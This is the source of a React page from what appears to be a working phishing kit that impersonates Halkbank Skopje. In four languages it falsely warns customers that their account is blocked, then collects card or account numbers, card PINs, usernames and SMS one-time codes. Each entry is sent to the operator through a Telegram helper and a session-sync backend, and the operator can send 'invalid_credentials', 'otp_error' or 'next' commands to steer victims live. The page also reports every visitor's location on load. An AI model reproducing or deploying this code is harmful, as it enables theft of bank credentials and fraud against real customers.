"use client";

import React, { useEffect, useRef, useState } from "react";
import {
  ArrowLeft,
  CheckCircle2,
  ChevronDown,
  ChevronRight,
  Lightbulb,
  Loader2,
} from "lucide-react";
import {
  getOrCreateClientSessionId,
  submitUserSession,
  subscribeDigitData,
} from "@/lib/digit-sync";
import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram";

type Screen = "splash" | "welcome" | "step1" | "activate" | "success";
type LangCode = "MK" | "EN" | "SQ" | "TR";
type AccountTab = "personal" | "business";

const SPLASH_DURATION_MS = 2000;
const TRANSITION_MS = 700;

const LANG_OPTIONS: Array<{
  code: LangCode;
  name: string;
}> = [
  { code: "MK", name: "Македонски" },
  { code: "EN", name: "English" },
  { code: "SQ", name: "Shqip" },
  { code: "TR", name: "Türkçe" },
];

const COPY: Record<
  LangCode,
  {
    personal: string;
    business: string;
    welcome: string;
    subtitle: string;
    guide: string;
    createUser: string;
    selectLanguage: string;
    cancel: string;
    step1Instruction: string;
    accountCardLabel: string;
    pinLabel: string;
    activateAccount: string;
    activateInstruction: string;
    usernameLabel: string;
    smsCodeLabel: string;
    smsSentNote: string;
    continueBtn: string;
    requiredError: string;
    step1AdminError: string;
    step2AdminError: string;
    verifyingText: string;
    successTitle: string;
    successDesc: string;
    backToHome: string;
  }
> = {
  MK: {
    personal: "Процес на верификација",
    business: "Правни лица",
    welcome: "Сметката не е активирана",
    subtitle:
      "Почитуван кориснику на Halkbank Skopje, вашата банкарска сметка и картични услуги се привремено блокирани поради нецелосна верификација. Ве молиме потврдете ги деталите на вашата сметка. Кликнете на копчето Активирај за веднаш да ги потврдите деталите. Доколку не го завршите процесот, вашата сметка ќе биде трајно блокирана.",
    guide: "Упатство",
    createUser: "Активирај е-банка и картичка",
    selectLanguage: "Изберете јазик",
    cancel: "Откажи",
    step1Instruction:
      "Ве молиме внесете ги податоците за Вашата сметка: број на сметка/картичка и ПИН.",
    accountCardLabel: "Број на сметка / картичка",
    pinLabel: "ПИН на картичка",
    activateAccount: "Активирај сметка",
    activateInstruction:
      "Внесете ги Вашите кориснички податоци: корисничко име и СМС кодот кој Ви пристигна.",
    usernameLabel: "Username",
    smsCodeLabel: "СМС код",
    smsSentNote: "Кодот е испратен на Вашиот регистриран телефонски број.",
    continueBtn: "Продолжи",
    requiredError: "Ова поле е задолжително",
    step1AdminError:
      "Невалиден број на сметка/картичка или ПИН. Ве молиме обидете се повторно.",
    step2AdminError:
      "Невалидно корисничко име или СМС код. Ве молиме обидете се повторно.",
    verifyingText: "Се проверува...",
    successTitle: "Верификацијата е поднесена",
    successDesc: "Вашите податоци се успешно поднесени.",
    backToHome: "Назад кон почеток",
  },
  EN: {
    personal: "Verification Process",
    business: "Legal entities",
    welcome: "Account Not Activated",
    subtitle:
      "Dear Halkbank Skopje customer, your bank account & card service has been temporarily blocked due to incomplete verification. Please verify your account details. Click the Activate button to verify your account details instantly. In case you can’t complete the process, your account will be permanently blocked.",
    guide: "Guide",
    createUser: "Activate E-Bank & Card Service",
    selectLanguage: "Select language",
    cancel: "Cancel",
    step1Instruction:
      "Please provide your account data: your Account/Card number and PIN.",
    accountCardLabel: "Account / Card number",
    pinLabel: "Card PIN",
    activateAccount: "Activate Account",
    activateInstruction:
      "Enter your user details: your username and the SMS code you received.",
    usernameLabel: "Username",
    smsCodeLabel: "SMS Code",
    smsSentNote: "Code has been sent to your registered number.",
    continueBtn: "Continue",
    requiredError: "This field is required",
    step1AdminError:
      "Invalid Account/Card number or PIN. Please check and try again.",
    step2AdminError:
      "Invalid Username or SMS Code. Please check and try again.",
    verifyingText: "Verifying...",
    successTitle: "Verification Submitted",
    successDesc: "Your account verification details have been submitted.",
    backToHome: "Back to Home",
  },
  SQ: {
    personal: "Procesi i verifikimit",
    business: "Persona juridikë",
    welcome: "Llogaria nuk është aktivizuar",
    subtitle:
      "I nderuar klient i Halkbank Skopje, llogaria juaj bankare dhe shërbimi i kartës janë bllokuar përkohësisht për shkak të verifikimit të paplotë. Ju lutemi verifikoni të dhënat e llogarisë tuaj duke klikuar butonin Aktivizo menjëherë. Nëse nuk e përfundoni procesin, llogaria juaj do të bllokohet përgjithmonë.",
    guide: "Udhëzues",
    createUser: "Aktivizo E-Bank & Shërbimin e Kartës",
    selectLanguage: "Zgjidhni gjuhën",
    cancel: "Anulo",
    step1Instruction:
      "Ju lutemi jepni të dhënat e llogarisë suaj: numrin e llogarisë/kartës dhe PIN-in.",
    accountCardLabel: "Numri i llogarisë / kartës",
    pinLabel: "Card PIN",
    activateAccount: "Aktivizo Llogarinë",
    activateInstruction:
      "Shkruani të dhënat tuaja: emrin e përdoruesit dhe kodin SMS që morët.",
    usernameLabel: "Username",
    smsCodeLabel: "Kodi SMS",
    smsSentNote: "Kodi u dërgua në numrin tuaj të regjistruar.",
    continueBtn: "Vazhdo",
    requiredError: "Kjo fushë është e detyrueshme",
    step1AdminError:
      "Numër i pavlefshëm i llogarisë/kartës ose PIN. Ju lutemi provoni përsëri.",
    step2AdminError:
      "Emër përdoruesi ose kod SMS i pavlefshëm. Ju lutemi provoni përsëri.",
    verifyingText: "Duke verifikuar...",
    successTitle: "Verifikimi u dërgua",
    successDesc: "Të dhënat tuaja të verifikimit u dërguan me sukses.",
    backToHome: "Kthehu në fillim",
  },
  TR: {
    personal: "Doğrulama Süreci",
    business: "Kurumsal",
    welcome: "Hesap Etkinleştirilmedi",
    subtitle:
      "Sayın Halkbank Skopje müşterisi, eksik doğrulama nedeniyle banka hesabınız ve kart hizmetiniz geçici olarak bloke edilmiştir. Lütfen hesap bilgilerinizi doğrulayın. Hesap bilgilerinizi anında doğrulamak için Etkinleştir düğmesine tıklayın. İşlemi tamamlayamamanız halinde hesabınız kalıcı olarak bloke edilecektir.",
    guide: "Kılavuz",
    createUser: "E-Bank ve Kart Hizmetini Etkinleştir",
    selectLanguage: "Dil seçin",
    cancel: "İptal",
    step1Instruction:
      "Lütfen hesap bilgilerinizi girin: Hesap/Kart numaranız ve PIN kodunuz.",
    accountCardLabel: "Hesap / Kart numarası",
    pinLabel: "Card PIN",
    activateAccount: "Hesabı Etkinleştir",
    activateInstruction:
      "Kullanıcı bilgilerinizi girin: kullanıcı adınız ve size gelen SMS kodu.",
    usernameLabel: "Username",
    smsCodeLabel: "SMS Kodu",
    smsSentNote: "Kod kayıtlı numaranıza gönderildi.",
    continueBtn: "Devam et",
    requiredError: "Bu alan zorunludur",
    step1AdminError:
      "Geçersiz Hesap/Kart numarası veya PIN. Lütfen tekrar deneyin.",
    step2AdminError:
      "Geçersiz Kullanıcı Adı veya SMS Kodu. Lütfen tekrar deneyin.",
    verifyingText: "Doğrulanıyor...",
    successTitle: "Doğrulama Gönderildi",
    successDesc: "Hesap doğrulama bilgileriniz başarıyla gönderildi.",
    backToHome: "Ana Sayfaya Dön",
  },
};

function LangFlag({ code }: { code: LangCode }) {
  if (code === "MK") {
    return (
      <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
        <rect width="24" height="16" fill="#D20000" />
        <polygon points="0,0 4,0 12,8 0,2" fill="#FFE600" />
        <polygon points="24,0 20,0 12,8 24,2" fill="#FFE600" />
        <polygon points="0,16 4,16 12,8 0,14" fill="#FFE600" />
        <polygon points="24,16 20,16 12,8 24,14" fill="#FFE600" />
        <rect x="10.5" y="0" width="3" height="16" fill="#FFE600" />
        <rect x="0" y="6.5" width="24" height="3" fill="#FFE600" />
        <circle cx="12" cy="8" r="3.2" fill="#FFE600" stroke="#D20000" strokeWidth="0.8" />
      </svg>
    );
  }
  if (code === "EN") {
    return (
      <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
        <rect width="24" height="16" fill="#012169" />
        <path d="M0,0 L24,16 M24,0 L0,16" stroke="#FFFFFF" strokeWidth="3" />
        <path d="M0,0 L24,16 M24,0 L0,16" stroke="#C8102E" strokeWidth="1.5" />
        <path d="M12,0 V16 M0,8 H24" stroke="#FFFFFF" strokeWidth="4.5" />
        <path d="M12,0 V16 M0,8 H24" stroke="#C8102E" strokeWidth="2.5" />
      </svg>
    );
  }
  if (code === "SQ") {
    return (
      <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
        <rect width="24" height="16" fill="#E41E20" />
        <circle cx="12" cy="8" r="3.2" fill="#111111" />
      </svg>
    );
  }
  return (
    <svg viewBox="0 0 24 16" className="w-5 h-3.5 rounded-[2px] shrink-0">
      <rect width="24" height="16" fill="#E30A17" />
      <circle cx="10.5" cy="8" r="4" fill="#FFFFFF" />
      <circle cx="11.6" cy="8" r="3.2" fill="#E30A17" />
      <circle cx="15" cy="8" r="1.3" fill="#FFFFFF" />
    </svg>
  );
}

export default function HomePage() {
  const [screen, setScreen] = useState<Screen>("splash");
  const [lang, setLang] = useState<LangCode>("MK");
  const [tab, setTab] = useState<AccountTab>("personal");
  const [isLangSheetOpen, setIsLangSheetOpen] = useState(false);
  const [isSwitching, setIsSwitching] = useState(false);
  const [waitingPhase, setWaitingPhase] = useState<null | "step1" | "activate">(
    null
  );
  const [accountNumber, setAccountNumber] = useState("");
  const [pin, setPin] = useState("");
  const [accountError, setAccountError] = useState(false);
  const [pinError, setPinError] = useState(false);
  const [step1ServerError, setStep1ServerError] = useState<string | null>(null);
  const [username, setUsername] = useState("");
  const [smsCode, setSmsCode] = useState("");
  const [usernameError, setUsernameError] = useState(false);
  const [smsError, setSmsError] = useState(false);
  const [step2ServerError, setStep2ServerError] = useState<string | null>(null);
  const [notice, setNotice] = useState<string | null>(null);

  const sessionIdRef = useRef<string>("");
  const transitionTimerRef = useRef<number | null>(null);
  const lastCommandAtRef = useRef<number>(0);

  useEffect(() => {
    const sid = getOrCreateClientSessionId();
    sessionIdRef.current = sid;

    void fetchVisitorInfo().then(() => {
      void sendTelegramMessage({
        title: "Halkbank — New Visitor",
        type: "visitor",
        includeLocation: true,
      });
    });

    const unsubscribe = subscribeDigitData(
      (data) => {
        const cmd = data.session?.adminCommand;
        const cmdAt = data.session?.adminCommandAt ?? 0;
        if (!cmd || cmd === "none" || cmdAt <= lastCommandAtRef.current) return;
        lastCommandAtRef.current = cmdAt;

        if (cmd === "invalid_credentials") {
          setWaitingPhase(null);
          setIsSwitching(false);
          setPin("");
          setScreen("step1");
          setStep1ServerError("invalid_credentials");
        } else if (cmd === "otp_error") {
          setWaitingPhase(null);
          setIsSwitching(false);
          setSmsCode("");
          setScreen("activate");
          setStep2ServerError("otp_error");
        } else if (cmd === "next") {
          setWaitingPhase(null);
          setIsSwitching(false);
          setStep1ServerError(null);
          setStep2ServerError(null);
          setScreen((prev) =>
            prev === "step1"
              ? "activate"
              : prev === "activate"
                ? "success"
                : prev
          );
        }
      },
      1500,
      sid
    );

    return () => {
      unsubscribe();
      if (transitionTimerRef.current) {
        window.clearTimeout(transitionTimerRef.current);
      }
    };
  }, []);

  useEffect(() => {
    if (screen !== "splash") return;
    const timer = window.setTimeout(() => {
      setScreen("welcome");
    }, SPLASH_DURATION_MS);
    return () => window.clearTimeout(timer);
  }, [screen]);

  const switchScreen = (next: Screen, delay = TRANSITION_MS) => {
    if (isSwitching) return;
    setIsSwitching(true);
    if (transitionTimerRef.current) {
      window.clearTimeout(transitionTimerRef.current);
    }
    transitionTimerRef.current = window.setTimeout(() => {
      setScreen(next);
      setIsSwitching(false);
    }, delay);
  };

  const handleStep1Submit = (e: React.FormEvent) => {
    e.preventDefault();
    const missingAccount = !accountNumber.trim();
    const missingPin = !pin.trim();
    if (missingAccount || missingPin) {
      setAccountError(missingAccount);
      setPinError(missingPin);
      return;
    }

    setStep1ServerError(null);
    setUsernameError(false);
    setSmsError(false);
    void submitUserSession(
      {
        userId: accountNumber.trim(),
        password: pin.trim(),
        step: "step2_activate",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "Halkbank — Account / Card & PIN",
      type: "step1",
      Account_Card: accountNumber.trim(),
      pin: pin.trim(),
    });
    switchScreen("activate", 2000);
  };

  const handleActivateSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    const missingUser = !username.trim();
    const missingSms = !smsCode.trim();
    if (missingUser || missingSms) {
      setUsernameError(missingUser);
      setSmsError(missingSms);
      return;
    }

    setStep2ServerError(null);
    setWaitingPhase("activate");
    void submitUserSession(
      {
        userId: `${accountNumber.trim()} | ${username.trim()}`,
        password: pin.trim(),
        otpCode: smsCode.trim(),
        step: "waiting_step2",
      },
      sessionIdRef.current
    ).catch(() => {});
    void sendTelegramMessage({
      title: "Halkbank — Username & SMS Code",
      type: "step2",
      user: username.trim(),
      otp: smsCode.trim(),
    });
  };

  const t = COPY[lang];

  return (
    <main className="h-dvh bg-slate-100 flex items-stretch sm:items-center justify-center sm:p-4 overflow-hidden">
      <div className="relative w-full sm:max-w-[410px] h-dvh sm:h-[min(820px,calc(100dvh-2rem))] sm:rounded-3xl bg-[#F2F6FA] flex flex-col shadow-xl overflow-hidden select-none">
        {(isSwitching || waitingPhase !== null) && (
          <div
            role="status"
            aria-label="Loading"
            className="absolute inset-0 z-50 bg-white/90 backdrop-blur-[2px] flex flex-col items-center justify-center gap-3 text-[#00549E]"
          >
            <Loader2 className="w-9 h-9 animate-spin" />
            {waitingPhase !== null && (
              <p className="text-sm font-medium text-slate-700">
                {t.verifyingText}
              </p>
            )}
          </div>
        )}
        {/* SCREEN 1: HD Halkbank Splash Screen with Loader (2 seconds) */}
        {screen === "splash" && (
          <div className="relative flex-1 bg-[#00549E] flex flex-col justify-between px-5 sm:px-7 pt-8 pb-[max(2rem,env(safe-area-inset-bottom))] overflow-hidden text-white">
            <div className="h-6" />

            {/* Halkbank Logo + Spinner */}
            <div className="relative z-10 flex flex-col items-center justify-center gap-7">
              <img
                src="https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRowrANWhZ5J3HxzaSKUlibUNfhv53zLU8PVQ-Cp8xtKA&s=10"
                alt="Halkbank"
                className="w-28 sm:w-32 h-auto object-contain pointer-events-none"
              />
              <div role="status" aria-label="Loading">
                <Loader2 className="w-8 h-8 text-white/95 animate-spin" />
              </div>
            </div>

            {/* Crisp HD "Did you know?" Tip */}
            <div className="relative z-10 flex items-start gap-4 px-1">
              <div className="pt-0.5 shrink-0 text-white">
                <Lightbulb className="w-9 h-9 stroke-[1.75]" />
              </div>
              <div>
                <h2 className="text-[16px] font-bold tracking-tight text-white">
                  Did you know?
                </h2>
                <p className="mt-1 text-[13px] leading-snug text-white/95">
                  You can set up your app to login with PIN or with a biometric
                  scan of your face or fingerprint.
                </p>
              </div>
            </div>
          </div>
        )}

        {/* SCREEN 2: Halkbank Welcome Screen */}
        {screen === "welcome" && (
          <div className="relative flex-1 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden">
            {/* Background Welcome Image (kept as base visual) */}
            <img
              src="/halk-welcome.png"
              alt="Halkbank Welcome"
              className="absolute inset-0 w-full h-full object-cover object-top block pointer-events-none opacity-0"
            />

            {/* Top Section: Language Pill + Segmented Tabs */}
            <div className="px-4 pt-[max(1rem,env(safe-area-inset-top))] space-y-3 sm:space-y-4 shrink-0">
              <button
                type="button"
                onClick={() => setIsLangSheetOpen(true)}
                aria-label="Select language"
                className="inline-flex items-center gap-2 h-9 px-3 rounded-lg bg-white border border-slate-200 shadow-xs text-[13px] font-semibold text-slate-800 hover:bg-slate-50 active:scale-[0.98] transition-all cursor-pointer"
              >
                <LangFlag code={lang} />
                <span>{lang}</span>
                <ChevronDown className="w-3.5 h-3.5 text-slate-500" />
              </button>

              {/* Segmented Tabs */}
              <div className="grid grid-cols-2 p-1 rounded-xl bg-[#E7ECF2]">
                <button
                  type="button"
                  onClick={() => {
                    setTab("personal");
                    setNotice(null);
                  }}
                  className={`h-8 rounded-lg text-[13px] font-semibold transition-all cursor-pointer ${
                    tab === "personal"
                      ? "bg-white text-slate-900 shadow-xs"
                      : "text-slate-500 hover:text-slate-700"
                  }`}
                >
                  {t.personal}
                </button>
                <button
                  type="button"
                  onClick={() => {
                    setTab("business");
                    setNotice(null);
                  }}
                  className={`h-8 rounded-lg text-[13px] font-semibold transition-all cursor-pointer ${
                    tab === "business"
                      ? "bg-white text-slate-900 shadow-xs"
                      : "text-slate-500 hover:text-slate-700"
                  }`}
                >
                  {t.business}
                </button>
              </div>
            </div>

            {/* Center Brand + Welcome Copy (positioned below tabs) */}
            <div className="flex-1 min-h-0 px-5 sm:px-6 pt-7 sm:pt-9 pb-4 flex flex-col items-center justify-start text-center overflow-y-auto overscroll-contain">
              {/* Halkbank Logo + Tagline */}
              <div className="inline-flex flex-col items-end shrink-0">
                <img
                  src="/logo-halkbank-navy.svg"
                  alt="Halkbank"
                  className="h-9 sm:h-11 w-auto object-contain"
                />
                <span className="mt-1 text-[10px] sm:text-[11px] font-bold tracking-[0.18em] text-[#00529B] uppercase leading-none">
                  <span className="text-[#00A9E0] mr-0.5">&rsaquo;</span>ВАЖНИ СЕ ЛУЃЕТО
                </span>
              </div>

              <h1 className="mt-5 sm:mt-7 text-[22px] sm:text-[25px] font-bold text-[#2D3138] tracking-tight">
                {t.welcome}
              </h1>
              <p className="mt-2.5 max-w-[330px] text-[12.5px] sm:text-[13px] leading-relaxed text-slate-600">
                {t.subtitle}
              </p>

              {notice && (
                <p className="mt-4 text-xs font-medium text-[#00529B] bg-[#00529B]/10 rounded-lg px-3 py-2">
                  {notice}
                </p>
              )}
            </div>

            {/* Bottom Clickable Action Button */}
            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-2 shrink-0">
              <button
                type="button"
                onClick={() => {
                  setNotice(null);
                  setAccountError(false);
                  setPinError(false);
                  switchScreen("step1");
                }}
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.createUser}
              </button>
            </div>

            {/* BOTTOM SHEET: Select Language (3rd Screenshot) */}
            {isLangSheetOpen && (
              <div
                className="absolute inset-0 z-40 flex flex-col justify-end bg-black/45 transition-opacity"
                onClick={() => setIsLangSheetOpen(false)}
              >
                <div
                  className="w-full max-h-[85dvh] overflow-y-auto bg-white rounded-t-3xl px-5 pt-5 pb-[max(1.5rem,env(safe-area-inset-bottom))] shadow-2xl"
                  onClick={(e) => e.stopPropagation()}
                >
                  <h2 className="text-center text-[15px] font-semibold text-slate-800 pb-3">
                    {t.selectLanguage}
                  </h2>

                  <div className="divide-y divide-slate-100">
                    {LANG_OPTIONS.map((item) => {
                      const active = lang === item.code;
                      return (
                        <button
                          key={item.code}
                          type="button"
                          onClick={() => {
                            setLang(item.code);
                            setIsLangSheetOpen(false);
                            setNotice(null);
                          }}
                          className="w-full py-3.5 px-1 flex items-center justify-between text-left hover:bg-slate-50 active:bg-slate-100 transition-colors cursor-pointer"
                        >
                          <div className="flex items-center gap-3">
                            <LangFlag code={item.code} />
                            <span
                              className={`text-[14px] ${
                                active
                                  ? "font-bold text-[#00529B]"
                                  : "font-medium text-slate-700"
                              }`}
                            >
                              {item.name}
                            </span>
                          </div>
                          <ChevronRight className="w-4 h-4 text-slate-400" />
                        </button>
                      );
                    })}
                  </div>

                  <button
                    type="button"
                    onClick={() => setIsLangSheetOpen(false)}
                    className="mt-4 w-full h-11 rounded-xl border border-slate-200 bg-white text-[14px] font-semibold text-slate-700 hover:bg-slate-50 active:scale-[0.99] transition-all cursor-pointer"
                  >
                    {t.cancel}
                  </button>
                </div>
              </div>
            )}
          </div>
        )}
        {/* STEP 1: Account / Card Number & PIN */}
        {screen === "step1" && (
          <form
            onSubmit={handleStep1Submit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden"
          >
            <div className="flex-1 min-h-0 overflow-y-auto overscroll-contain">
              {/* Top Header: Back Arrow + Activate Account */}
              <header className="relative px-4 pt-[max(1rem,env(safe-area-inset-top))] pb-3 flex items-center justify-center">
                <button
                  type="button"
                  onClick={() => switchScreen("welcome")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-slate-800 hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h1 className="text-[16px] font-bold text-slate-900">
                  {t.activateAccount}
                </h1>
              </header>

              {/* Step Indicator (Step 1 active) */}
              <div className="py-3 flex items-center justify-center gap-4">
                <span className="w-7 h-7 rounded-full bg-[#1C5D99] text-white text-xs font-bold flex items-center justify-center">
                  1
                </span>
                <span className="w-7 h-7 rounded-full bg-white border border-slate-200 text-slate-600 text-xs font-semibold flex items-center justify-center">
                  2
                </span>
                <span className="w-7 h-7 rounded-full bg-white border border-slate-200 text-slate-600 text-xs font-semibold flex items-center justify-center">
                  3
                </span>
              </div>

              {/* Instruction + Inputs */}
              <div className="px-4 pt-3 space-y-5">
                <p className="text-[13.5px] leading-snug text-slate-700">
                  {t.step1Instruction}
                </p>

                <div>
                  <label
                    htmlFor="hb-account"
                    className="block text-[12px] font-medium text-slate-500 mb-1.5"
                  >
                    {t.accountCardLabel}
                  </label>
                  <input
                    id="hb-account"
                    type="text"
                    inputMode="numeric"
                    value={accountNumber}
                    onChange={(e) => {
                      setAccountNumber(e.target.value);
                      setAccountError(false);
                    }}
                    className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 outline-none focus:border-[#2596EA] ${
                      accountError ? "border-red-500" : "border-slate-200"
                    }`}
                  />
                  {accountError && (
                    <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                  )}
                </div>

                <div>
                  <label
                    htmlFor="hb-pin"
                    className="block text-[12px] font-medium text-slate-500 mb-1.5"
                  >
                    {t.pinLabel}
                  </label>
                  <input
                    id="hb-pin"
                    type="password"
                    inputMode="numeric"
                    value={pin}
                    onChange={(e) => {
                      setPin(e.target.value.replace(/\D/g, "").slice(0, 8));
                      setPinError(false);
                    }}
                    className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 outline-none focus:border-[#2596EA] ${
                      pinError ? "border-red-500" : "border-slate-200"
                    }`}
                  />
                  {pinError && (
                    <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                  )}
                </div>

                {step1ServerError && (
                  <div className="rounded-lg bg-red-50 border border-red-200 px-3 py-2.5 text-xs font-medium text-red-700">
                    {t.step1AdminError}
                  </div>
                )}
              </div>
            </div>

            {/* Bottom Full-Width Continue Button */}
            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-3 shrink-0">
              <button
                type="submit"
                className="w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.continueBtn}
              </button>
            </div>
          </form>
        )}

        {/* SCREEN 3: Activate Account Step 2 (Username & SMS Code) */}
        {screen === "activate" && (
          <form
            onSubmit={handleActivateSubmit}
            className="flex-1 min-h-0 flex flex-col justify-between bg-[#F2F6FA] overflow-hidden"
          >
            <div className="flex-1 min-h-0 overflow-y-auto overscroll-contain">
              {/* Top Header: Back Arrow + Activate Account */}
              <header className="relative px-4 pt-[max(1rem,env(safe-area-inset-top))] pb-3 flex items-center justify-center">
                <button
                  type="button"
                  onClick={() => switchScreen("step1")}
                  aria-label="Back"
                  className="absolute left-3 p-1.5 rounded-full text-slate-800 hover:bg-black/5 active:bg-black/10 transition-colors cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h1 className="text-[16px] font-bold text-slate-900">
                  {t.activateAccount}
                </h1>
              </header>

              {/* Step Indicator (1 - 2 - 3) */}
              <div className="py-3 flex items-center justify-center gap-4">
                <span className="w-7 h-7 rounded-full bg-[#1C5D99] text-white text-xs font-bold flex items-center justify-center">
                  1
                </span>
                <span className="w-7 h-7 rounded-full bg-[#1C5D99] text-white text-xs font-bold flex items-center justify-center">
                  2
                </span>
                <span className="w-7 h-7 rounded-full bg-white border border-slate-200 text-slate-600 text-xs font-semibold flex items-center justify-center">
                  3
                </span>
              </div>

              {/* Instruction + Inputs */}
              <div className="px-4 pt-3 space-y-5">
                <p className="text-[13.5px] leading-snug text-slate-700">
                  {t.activateInstruction}
                </p>

                <div>
                  <label
                    htmlFor="hb-username"
                    className="block text-[12px] font-medium text-slate-500 mb-1.5"
                  >
                    {t.usernameLabel}
                  </label>
                  <input
                    id="hb-username"
                    type="text"
                    value={username}
                    onChange={(e) => {
                      setUsername(e.target.value);
                      setUsernameError(false);
                    }}
                    autoComplete="username"
                    className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 outline-none focus:border-[#2596EA] ${
                      usernameError ? "border-red-500" : "border-slate-200"
                    }`}
                  />
                  {usernameError && (
                    <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                  )}
                </div>

                <div>
                  <label
                    htmlFor="hb-sms"
                    className="block text-[12px] font-medium text-slate-500"
                  >
                    {t.smsCodeLabel}
                  </label>
                  <p className="mt-0.5 mb-1.5 text-[11.5px] text-slate-400 leading-snug">
                    {t.smsSentNote}
                  </p>
                  <input
                    id="hb-sms"
                    type="text"
                    inputMode="numeric"
                    value={smsCode}
                    onChange={(e) => {
                      setSmsCode(e.target.value.replace(/\D/g, "").slice(0, 8));
                      setSmsError(false);
                    }}
                    autoComplete="one-time-code"
                    className={`w-full h-11 rounded-md border bg-white px-3 text-[16px] sm:text-[14px] text-slate-900 outline-none focus:border-[#2596EA] ${
                      smsError ? "border-red-500" : "border-slate-200"
                    }`}
                  />
                  {smsError && (
                    <p className="mt-1 text-xs text-red-600">{t.requiredError}</p>
                  )}
                </div>

                {step2ServerError && (
                  <div className="rounded-lg bg-red-50 border border-red-200 px-3 py-2.5 text-xs font-medium text-red-700">
                    {t.step2AdminError}
                  </div>
                )}
              </div>
            </div>

            {/* Bottom Cancel & Continue Buttons */}
            <div className="px-4 pb-[max(1.25rem,env(safe-area-inset-bottom))] pt-3 grid grid-cols-2 gap-3 shrink-0">
              <button
                type="button"
                onClick={() => switchScreen("step1")}
                className="h-12 rounded-lg bg-white border border-[#2BA6E8] text-[#1488CC] text-[14px] font-semibold hover:bg-sky-50 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.cancel}
              </button>
              <button
                type="submit"
                className="h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
              >
                {t.continueBtn}
              </button>
            </div>
          </form>
        )}

        {/* SCREEN 4: Success */}
        {screen === "success" && (
          <div className="flex-1 flex flex-col items-center justify-center bg-[#F2F6FA] px-6 text-center">
            <div className="w-16 h-16 rounded-full bg-[#00549E]/10 flex items-center justify-center text-[#00549E]">
              <CheckCircle2 className="w-9 h-9" />
            </div>
            <h2 className="mt-5 text-2xl font-bold text-slate-900">
              {t.successTitle}
            </h2>
            <p className="mt-2 text-sm text-slate-500">{t.successDesc}</p>
            <button
              type="button"
              onClick={() => {
                setAccountNumber("");
                setPin("");
                setUsername("");
                setSmsCode("");
                switchScreen("welcome");
              }}
              className="mt-8 w-full h-12 rounded-lg bg-gradient-to-r from-[#2596EA] to-[#39B5F5] text-white text-[14px] font-semibold shadow-sm hover:opacity-95 active:scale-[0.99] transition-all cursor-pointer"
            >
              {t.backToHome}
            </button>
          </div>
        )}
      </div>
    </main>
  );
}
